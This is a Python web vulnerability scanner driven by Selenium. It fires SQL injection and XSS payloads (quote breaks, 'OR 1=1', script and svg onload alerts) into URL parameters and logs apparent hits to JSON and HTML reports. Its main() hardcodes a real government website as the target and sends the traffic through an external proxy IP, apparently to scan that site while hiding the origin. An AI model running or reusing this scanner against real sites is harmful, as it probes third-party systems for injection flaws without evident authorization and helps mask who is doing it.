#!/usr/bin/env python3
"""
Advanced Selenium Web Fuzzer
- Перехват HTTP
- SQLi (error-based)
- Reflected XSS
- DOM-based XSS
- JSON + HTML отчёты
"""

import json
from datetime import datetime
from urllib.parse import urlparse, parse_qs, urlencode

from seleniumwire import webdriver
from selenium.webdriver.chrome.options import Options


# ==================== Конфигурация ====================

SQLI_PAYLOADS = ["'", "\"", "' OR '1'='1"]
SQL_ERROR_SIGNATURES = [
    "sql syntax", "mysql", "sqlite",
    "postgresql", "oracle", "odbc"
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "\"><svg/onload=alert(1)>",
]

PAGE_LOAD_TIMEOUT = 10


# ==================== Report storage ====================

REPORT = {
    "target": None,
    "proxy": None,
    "generated_at": None,
    "findings": {
        "sqli": [],
        "reflected_xss": [],
        "dom_xss": [],
    },
    "http_requests": []
}


# ==================== Utils ====================

def print_section(title):
    print("\n" + "=" * 70)
    print(title)
    print("=" * 70)


def create_driver(proxy):
    options = Options()
    options.add_argument("--headless=new")
    options.add_argument("--disable-gpu")

    seleniumwire_options = {}
    if proxy:
        seleniumwire_options = {
            "proxy": {
                "http": proxy,
                "https": proxy
            }
        }

    driver = webdriver.Chrome(
        options=options,
        seleniumwire_options=seleniumwire_options
    )
    driver.set_page_load_timeout(PAGE_LOAD_TIMEOUT)
    return driver


def fetch(driver, url):
    script = """
    const url = arguments[0];
    const cb = arguments[1];
    fetch(url)
      .then(r => r.text().then(t => cb({status: r.status, body: t})))
      .catch(e => cb({status: null, body: String(e)}));
    """
    return driver.execute_async_script(script, url)


# ==================== Detectors ====================

def check_sqli(driver, base_url):
    print_section("SQL Injection (error-based)")

    parsed = urlparse(base_url)
    params = parse_qs(parsed.query) or {"id": ["1"]}

    for param in params:
        for payload in SQLI_PAYLOADS:
            qp = params.copy()
            qp[param] = payload
            url = parsed._replace(
                query=urlencode(qp, doseq=True)
            ).geturl()

            result = fetch(driver, url)
            body = result["body"].lower()

            for sig in SQL_ERROR_SIGNATURES:
                if sig in body:
                    print(f"[SQLi?] {url} ({sig})")
                    REPORT["findings"]["sqli"].append({
                        "url": url,
                        "parameter": param,
                        "payload": payload,
                        "signature": sig
                    })
                    break


def check_reflected_xss(driver, base_url):
    print_section("Reflected XSS")

    parsed = urlparse(base_url)
    params = parse_qs(parsed.query) or {"q": ["test"]}

    for param in params:
        for payload in XSS_PAYLOADS:
            qp = params.copy()
            qp[param] = payload
            url = parsed._replace(
                query=urlencode(qp, doseq=True)
            ).geturl()

            result = fetch(driver, url)

            if payload in result["body"]:
                print(f"[XSS?] {url}")
                REPORT["findings"]["reflected_xss"].append({
                    "url": url,
                    "parameter": param,
                    "payload": payload
                })


def check_dom_xss(driver, base_url):
    print_section("DOM-based XSS")

    parsed = urlparse(base_url)
    params = parse_qs(parsed.query) or {"x": ["1"]}

    for param in params:
        for payload in XSS_PAYLOADS:
            qp = params.copy()
            qp[param] = payload
            url = parsed._replace(
                query=urlencode(qp, doseq=True)
            ).geturl()

            try:
                driver.get(url)
            except Exception:
                continue

            dom = driver.execute_script(
                "return document.documentElement.innerHTML;"
            )

            if payload in dom:
                print(f"[DOM-XSS?] {url}")
                REPORT["findings"]["dom_xss"].append({
                    "url": url,
                    "parameter": param,
                    "payload": payload
                })


def collect_http_logs(driver):
    for req in driver.requests:
        if req.response:
            REPORT["http_requests"].append({
                "method": req.method,
                "url": req.url,
                "status": req.response.status_code
            })


# ==================== Report Output ====================

def save_json_report(filename="report.json"):
    with open(filename, "w", encoding="utf-8") as f:
        json.dump(REPORT, f, indent=2, ensure_ascii=False)
    print(f"[+] JSON отчёт сохранён: {filename}")


def save_html_report(filename="report.html"):
    html = f"""
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<title>Security Scan Report</title>
<style>
body {{ font-family: Arial; margin: 20px; }}
h1 {{ color: #333; }}
h2 {{ border-bottom: 1px solid #ccc; }}
pre {{ background: #f5f5f5; padding: 10px; }}
.bad {{ color: darkred; }}
</style>
</head>
<body>

<h1>Security Scan Report</h1>
<p><b>Target:</b> {REPORT['target']}</p>
<p><b>Generated:</b> {REPORT['generated_at']}</p>

<h2>SQL Injection</h2>
<pre>{json.dumps(REPORT['findings']['sqli'], indent=2)}</pre>

<h2>Reflected XSS</h2>
<pre>{json.dumps(REPORT['findings']['reflected_xss'], indent=2)}</pre>

<h2>DOM-based XSS</h2>
<pre>{json.dumps(REPORT['findings']['dom_xss'], indent=2)}</pre>

<h2>HTTP Requests</h2>
<pre>{json.dumps(REPORT['http_requests'], indent=2)}</pre>

</body>
</html>
"""
    with open(filename, "w", encoding="utf-8") as f:
        f.write(html)
    print(f"[+] HTML отчёт сохранён: {filename}")


# ==================== Public API ====================

def run_fuzzer(target_url: str, proxy: str | None = None):
    REPORT["target"] = target_url
    REPORT["proxy"] = proxy
    REPORT["generated_at"] = datetime.utcnow().isoformat()

    driver = create_driver(proxy)

    try:
        check_sqli(driver, target_url)
        check_reflected_xss(driver, target_url)
        check_dom_xss(driver, target_url)
        collect_http_logs(driver)
    finally:
        driver.quit()

    save_json_report()
    save_html_report()



def main():
    run_fuzzer(
        target_url='https://cherven.gov.by',
        proxy = '190.104.26.227:33638'
    )

if __name__ == '__main__':
    main()